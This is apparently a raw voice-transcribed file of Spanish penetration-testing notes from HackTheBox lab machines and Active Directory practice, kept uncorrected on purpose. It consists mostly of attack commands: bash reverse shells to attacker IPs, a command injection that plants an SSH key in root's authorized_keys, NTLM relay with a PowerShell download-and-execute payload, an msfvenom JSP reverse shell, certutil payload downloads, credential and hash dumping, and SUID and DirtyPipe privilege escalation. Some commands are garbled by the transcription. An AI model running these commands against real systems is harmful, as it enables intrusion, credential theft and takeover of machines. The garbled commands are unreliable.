# Apuntes (crudo)

> Archivo de referencia: lo que <usuario> fue mandando por voz-a-texto, **SIN enriquecer
> ni corregir** por el agente. Los errores de transcripción se conservan a propósito.
> Cualquier contraseña literal dictada está enmascarada como `[REDACTED]` por política
> de privacidad (no se persisten secretos reales en archivos del agente). Para la
> versión ya corregida y documentada, ver `MANUAL.md`.

---

## Recon / web / fuzzing

wfuzz:
    wfuzz -c --hc=404 -t 200 <ruta del diccionario> http://sea.htb/FUZZ

whatweb

gobuster

servidor http:
    python3 -m http.server 80
(sea.htb)

netcat listener:
    nc -nlvp 443

reverse shell:
    bash -c "bash -i >& /dev/tcp/10.10.16.6/443 0>&1"

---

## Tratamiento de consola (TTY)

    script /dev/null -c bash
    (Ctrl+Z)
    stty raw -echo; fg
    reset xterm
    export TERM=xterm
    export SHELL=bash
    stty rows 51 columns 189

---

## Enumeración Linux

    id
    whoami
    groups
    grep "sh$" /etc/passwd
    sudo -l
    find / -perm -4000 -type f 2>/dev/null
    ip a
    ip r
    ls -l /home/
    ss -nltp
    lsof

---

## Crackeo (hashcat)

    hashcat hash /usr/share/wordlists/rockyou.txt -O
(sin -m -> muestra los modos)

    hashcat hash /usr/share/wordlists/rockyou.txt -O -m 3200
(bcrypt)

---

## Inyección de comandos (dashboard corre como root)

el dashboard corre como root, ejecuta comandos
Burp detecta la ejecución de comandos

    cat /etc/passwd; whoami # |
(el # comenta lo que añade la app al final)

    cat /etc/passwd; curl <ip>/id_rsa.pub -o /root/.ssh/authorized_keys #
(analize log / enviar clave a authorized_keys)

truco JS para encriptar & a %26:
    window.location = window.location.href.replace(/&/g, , "%26")

crear claves para root:
    ssh-keygen

cambiar password de root:
    passwd root

---

## Túneles SSH

    ssh <user>@<ip> -L 8081:127.0.0.1:8080

    lsof
    ss -nltp

---

## Writeup Sea (HTB)

wfuzz descubre el panel de admin oculto
Burp detecta inyección
    cat /etc/passwd; whoami # |
-> confirma root

hashcat bcrypt crackea la credencial:
    hashcat hash /usr/share/wordlists/rockyou.txt -O -m 3200

ssh-keygen, enviar id_rsa.pub a authorized_keys vía curl
    cat /etc/passwd; curl <ip>/id_rsa.pub -o /root/.ssh/authorized_keys #

ssh root@sea.htb
cambiar password de root
leer flag

credencial obtenida: usuario `<usuario>`, password `[REDACTED]` (valor dictado en voz, no persistido)

---

## Writeup máquina de lab

usuario `<usuario>`, en grupo sudo (gid 27)
el entorno corre dentro de docker
montar sda2 del host dentro del contenedor:
    mount /dev/sda2 /mnt/mounted
leer la data del disco duro -> obtener la password del usuario

---

## Writeup Alert (HTB) — estrategia sxc

gobuster:
    gobuster dir -u http://alert.htb -w <seclists> -x php -t 200 -r --append-domain

el admin visita tu URL (bot), la info viene codificada en base64 en el puerto 80
decodificar:
    echo -n "<info>" | base64 -d

leer config de apache:
    /etc/apache2/sites-available/000-default.conf

/etc/passwd -> usuarios y passwords
sacar el subdominio y usuario/password que pide

---

## Writeup XSS -> os.system RCE -> SUID bash

gobuster + burp
el backend corre comandos con os.system -> RCE
reverse shell:
    bash -c "bash -i >& /dev/tcp/10.10.10.7/443 0>&1"

enumerar:
    id
    sudo -l

privesc SUID bash:
    chmod u+s /bin/bash
    bash -p

---

## Más apuntes (voz-a-texto)

Listar subdominios con gobuster:
    gobuster vhost -u http://<ip de la maquina> -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 200 --append-domain

para abrir cat especificando un lenguaje:
    cat targeted - l java
(voz-a-texto: probablemente `bat targeted -l java`)

set intercepta con burp el trafico hacia alguna web para analizar como esta la informacion
foxyproxy para agregar el proxy que sea burp. aqui se hace inyeccion nosqlinyyection al detectar que el login es una tecnologia nodejs

una pagina de apoyo es hacktricks

se vuelve a usar hacktricks ya que existe inyeccion en pdf

para decodificar en base64:
    echo -n '<la cadena de base64>' | base64 -d; echo

de ahi se lee uno de los archivos que contiene una de las contraseñas

esto es para ver que tipo de codename tiene linux:
    lsb_release -a

en el ejemplo con sudo -l se ve que privilegios tienes

salio que:
    (ALL) /usr/bin/node /usr/local/scripts/*.js

por lo tanto puedes ejecutar todo lo que termine con .js

ejemplo:
    sudo node /usr/local/scripts/../../../../tmp/malicious.js

eso permite ejecutar comandos con scripts de .js entonces se le da permisos a la bash con un comando que inyecte codigo con chmod u+s /bin/bash

despues se va a bash -p y le permite ejecutar comandos de root

---

## Apuntes Windows / Active Directory (voz-a-texto)

maquina windows

crackmapexec smb <ip>
(para escanear maquinas windows)

smbmap -H 10.10.10.100 -> lista los permisos de los recursos compartidos
smbmap -H <ip> -r Replication/active.htb/ -> para ver los recursos compartidos

usando smbmap se entra a las direcciones y se busca Group.xml y se descarga con --download
estas normalmente guardan las contraseñas hasheadas y con gpp-decrypt se pueden obtener

una vez obteniendo las credenciales con:
crackmapexec smb <ip> -u <usuario> -p <contraseña> --shares
(con esto se listan los recursos compartidos para ese usuario)

smbmap -H <ip> -u '<user>' -p <pass> -r Users/SVC_TGS/Desktop

con las credenciales nos podemos conectar remotamente con:
rpcclient -U "SVC_TGS%<password>" <ip>
# una vez dentro se pueden ejecutar comandos como:
# enumdomusers -> lista los usuarios del dominio
# enumdomgroups -> lista los grupos del dominio

rpccclient -U "SVC_TGS%<password>" <ip> -c 'querygroupmem 0x200'
(voz: probablemente rpcclient)

dependiendo del idenfitificador del usuario:
rpccclient -U "SVC_TGS%<password>" <ip> -c 'queryuser 0x1f4'

querydispinfo

cuando solo tienes el usuario y no la contraseña hay alternativas
GetNPUsers.py <ip>/ -no-pass -usersfile users.txt
(con esto se enumeran usuarios con fuerza bruta a partir de un diccionario)
kerbrute userenum --dc <ip> -d active.htb <lista de diccionarios>

para aplicar este ataque se tiene que sincronizar con la hora del controlador
se usa el sguiente comando que lo ajusta:
ntpdate <ip>

para ataques de directorio activo
para volver al formato normal con:
date -s "<fecha y hora>"

GetYserSPNs.py active.htb/SVC_TGS:<pass> -request
(voz: probablemente GetUserSPNs.py)
se obtiene el hash que se puede crackear para el usuario administrador

para crackearlo se usa el de john
en el hash esta la contraseña hasheada y el rockyou es un diccionario de muchas contras
john -w:$(locate rockyou.txt) hash

y con eso se obtiene la contra se verifica con:
crackmapexec smb <ip> -u <usuario> -p <contraseña>

con:
psexec.py <ip>/<usuario>:<pass>@<ip> cmd.exe

---

## Apuntes Windows AD — entorno DC / máquinas conectadas (voz-a-texto)

Envenamiento de transito

python3 Responder.py -I eth0 -rdw

cme smb 192.168.94.0/24 ataque de samba relay

si quieres comprometer una maquina de red local una vez sabiendo su ip se crea un archivo targets con el ip de la victima
se lanza el responder
  python3 Responder.py -I eth0 -rdw
  ntlmrelayx.py -tf targets.txt -smb2support

nishang este es el repo -> en la carpeta shells
se invoca el Invoke-PowerShellTCP.ps1 se copia la linea que esta dentro del script
para poder ganar un reverse shell
ahi se modifica la ip y se utiliza el puerto 4646
con rlwrap nc -lvnp 4646 se abre el puerto en escucha

ntlmrelayx.py -tf targets.txt -smb2support -c "powershell IEX(New-Object Net.WebClient).downloadString('http://<ip>:8000/PS.ps1')"
esto mandara a correr un script que tomara el control de la victima
con el responder activo tambien

===========================================================
ahora utilizando ipv6
podemos evenenar
mitm6 -d <dominio>
con esto ya se contamina el dominio ipv6

ntlmrelayx.py -6 -wh <mi-ip> -t smb://<victima-ip> -socks -debug -smb2support
con el samba erroneo podemos hacer socks y ver sus status de la red
y si el usuario que agarras es admin puedes aprovecharte de eso para hacer un tunel con proxychains

proxychains cme smb <ip-dominio> -u "<usuario>" -p "<pass(lo que sea)>" -d "<dominio>"
y para dumpear la sam se usa lo siguiente
proxychains cme smb <ip-dominio> -u "<usuario>" -p "<pass(lo que sea)>" -d "<dominio>" --sam 2>/dev/null

================================

como se obtienen las credenciales nos podemos conectar de forma remota a una shell
psexec.py <dominio>/<usuario>:<pass(escapando caracteres especiales)>@<ip-victima> cmd.exe
# esto nos dara una shell remota en la maquina victima

tambien con wmiexec.py <dominio>/<usuario>@<ip-victima> -hashes <la hash de la contraseña>
# esto nos dara una shell remota en la maquina victima

con crackmapexec podemos ver los usuarios y sus hashes
crackmapexec smb <ip-dominio> -u "<usuario>" -p "<pass>" --ntds vss y podemos loggearnos con su hash

====================================================
se detecta si el puerto del winrm esta activo para poder hacer uso de alguno de los servicios usando evil-winrm
evil-winrm -u 'SVC_SQLservice' -p <pass> -t 192.168.94.136

================================
nota (htb): ub apartado de htb donde se vulnero una maquina de ftp. se escaneo el puerto y se obtuvo la tecnologia. se conecta con ub usuario anonimo que acepta por defecto htb sin contraseña. se obtiene el archivo con gente y de ahi se obtiene la bandera.

nota (recon): para saber si la maquina es linux o windows se manda un ping y se ve el ttl de la respuesta. windows ttl 128, linux ttl 64 (y routers ~255). el ttl se va restando por cada salto en el camino asi que es solo una pista, no certeza. para confirmar usar nmap -O

nota (reconocimiento): se puede sospechar un firewall activo si nmap marca muchos puertos como filtered o si el ttl varia mucho entre pings consecutivos a la misma ip

## Writeup Admirer (HTB) — eWPT / OSWE / OSCP (crudo, <usuario>)

maquina Admirer y tecnicas eWPT , OSWE , oscp

montar servidor hhttp y esperar llamada
python3 -m http.server 80

<script src=<tu-ip>></script>

por nmap se pueden correr scripts para aplicar ciertas cosas  usando fuzzinf

nmap --script http-enum -p80 <ip> -oN webScan

tambein se usa wfuzz

 wfuzz -c -hd=404 -t 200 -w <wordlist(secList)> <url>/FUZZ


 esto para poder filtrar por extension
 wfuzz -c -hd=404 -t 200 -w <wordlist(secList)> -z list,php-html-txt <url>/FUZZ.FUZ2Z

 se hace por fuerza bruta

el nombre era parecido a adminer

se crea una db y un usuario en la db local

use Pwned;
create user 'pwned'@'<ip-vicitma>' identified by '<password>';
y se le da privilegios maximos

GRANT ALL on Pwned.* to 'pwned'@'<ip-vicitma>';

esto dentro de adminer

se ejecuta el siguiente comando

local data local infile '/var/www/html/index.php'
into tabla <database>.<table>;

ahora como escalar privilegiosd

sudo -l

se revisa en los scripts de python y con python -c 'import sys; print sys.path'
con este obtenemos las rutas
en esta maquina con los permisos se ve que tiene  permisos para setear variables de entorno entoncs
se usa
export PYTHONPATH=/tmp
y en python -c "import sys; print(sys.path)"

saldra como resultado la ruta que acabamos de usar

entonces creamos en el path /tmp el script de .py para secuestrarlo

sudo PYTHONPATH=/tmp /opt/scripts/admin_tasks.sh y corremos el .py
y corregimos el script que se crea en python para poder escalar privilegios

import os
os.system('chmod u+s /bin/bash')

## Analytics (eWPT) — nota cruda

al sacar el codename y obtenemos hitsu podemos intuir que se esta empleando docker
analizar subdominios con fuzz
wfuzz -c -t 200 --hw=10 -w <Diccionario secLists> -H "Host: FUZZ.<dominio>" http://<dominio>/
en peticiones de requests de python
burp= {'http': 'http://localhost:8080'}
request = requests.post(url, json=payload, headers=headers)
asi se usa para pasar proxies en una peticion de python
tcpdump -i <interfaz> icmp -n
con este comando captamos paquetes al mandar ping con ping -c 1 <ip_destino>
para saber si es un contenedor con el hostname y con ip a podemos ver la red
dentro del contenedor docker si ponemos
env -> nos saldra todas las variables de entorno del contenedor
de ahi se obtiene el usuario y contraseña y se obtiene el ssh
con uname -a se obtiene el SO y sobre ese se busca una vulnerabilidad o exploit adecuado
se encontro la vulnerabilidad y se exploto la maquina

## Antique — nota cruda

Escaneo de udp de puertos
nmap -sU --top-ports 100 --open -T5 -v -n <ip>
si el servicio es snmp hay una herramienta llamada snmpwalk
snmpwalk -c pyublic -v2c <ip>
apt install snmp-mibs-downloader
una vez descargado se modifica vim /etc/snmp/snmp.conf
se comenta mibs #mibs
si agregamos un 1 nos dara mas informacion
snmpwalk -c pyublic -v2c <ip> 1 esto por lo regular nos dan datos hexadecimales
y al leer esa data de la siguiente manera
echo "<hexadecimal_data>" | xargs | xxd -ps -r
esta maquina era con telnet entonces al conectarla con telnet con la contraseña que deciframos podemos ingresar
con telnet podemos ingresar con exec
por alguna extraña razon se podian ejecutar comandos desde la impresora asi que se hace el tratamiento de terminal
exec bash -c bash "bash -i >& /dev/tcp/<ip>/<port> 0>&1"
del otro lado estamos en escucha con el comando
nc -nlvp 443
se analizo si la maquina tenia python3
con which python3
python -c 'import pty; pty.spawn("/bin/bash")'
y luego tratamiento de la consola
se prueba una vulnerabilidad con gcc
which gcc para comprobar
con esto se puede explotar la vulnerabilidad de DirtyPipe-Exploit
https://github.com/Arinerron/CVE-2022-0847-DirtyPipe-Exploit
en el directorio tmp ahi se crea el script
se compila con gcc
gcc -o exploit exploit.c
al ejecutar el exploit
./exploit
si no escala hy manera poniendo la password aaron
cat /etc/passwd -> ahi lo va a inyectar
si no a la actingua
ls -la
tambien se pueden enumerar los puetos abiertos
netstat -nat
con curl se comprueba si tiene un servicio web
curl http://<ip>:<port>
se utiliza chisel se clona el repo
y se compila con go build -ldflags "-s -w" .
con chisel se le pasa a la maquina con wget
./chisel server --reverse -p 1234
en la maquina remota se ejecuta el cliente chisel
./chisel client <ip>:1234 R:4444:localhost:4444
se obtiene la tecnologia y se obtiene las vulnerabilidades esto es para crear un tunel entre el cliente y el atacante
cupsctl ErrorLog=/etc/passwd
curl -s -X GET http://<ip>:<port>/admin/log/error_log y al darle enter podemos ejecutar comandos de sistema
y de esa manera se puede obtener el acceso a root

## Artic — nota cruda

Se inspeccionan los puertos y se encuentran vulnerabilidades en searchploit y se encuentra un path travesal
en crackstation se crackean las constraseñas
se trato de explotar la plataforma coldfusion de adobe
se utiliza la herramienta msfvenom se busca los payloads
msfvenom -l payloads | grep jsp
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<tu_ip> LPORT=<tu_puerto> -f jsp -o shell.jsp
esto crea un archivo malicioso jsp
se sube ese archivo y se puede ejecutar para poder obtener una reverse shell
con rlwrap nc -nlvp 443
se pone en el puerto de escucha para poder obtener acceso remoto a la shell
como es windows podemos irnos a la raiz con cd C:\
y despues dir /r /s user.txt -> para buscar en los ficheros un archivo .txt para encontrar la clave
para escalar privilegios en windows
whoami /priv -> muestra los privilegios del usuario actual en windows
se ve que se tiene SeImpersonatePrivilege
Se usa la herramienta Jucity Potato
y tambien el netcat de eternallybored para windows
en el directorio Temp se crea la carpeta Privesc
se crea un servior con python donde le vamos a pasar los .exe
python3 -m http.server 8000
y desde la victima descargamos los archivos
certutil.exe -f -urlcache -split http://<tu_ip>:8000/<archivo.exe>
una vez el jucity potato se descarga, se ejecuta para intentar escalar privilegios en la máquina víctima
.\JP.exe -t * -l <port> -p C:\Windows\System32\cmd.exe -a "/c C:\Windows\Temp\Privesc\JP.exe -e cmd <tu ip> <puerto de escucha>"
Usuario: nc -nlvp <puerto de escucha>
esto hace que se ejecuten comandos como administrador

## PayloadsAllTheThings — nota cruda

hola en este repo hay cosas que nos ayuden https://github.com/swisskyrepo/payloadsallthethings , agregalo a notas de ciberseguridad

## /proc cmdline — nota cruda

para poder inspeccionar en la maquina se puede hacer un /proc/<num-random>/cmdline y se puedne obtener procesos que tengan el puerto abierto para poder buscar exploits . eso tambien va para los apuntes

## js-beautify — nota cruda

En mis apuntes de hack agrega esta cosa que descubrí la ofuscación de archivos web con curl -s <api con el .js> | js-beautify

## Burp command injection — nota cruda

También aprendimos que se pueden inyectar comandos en burpsuit con &(whoami) si encontramos la api correcta
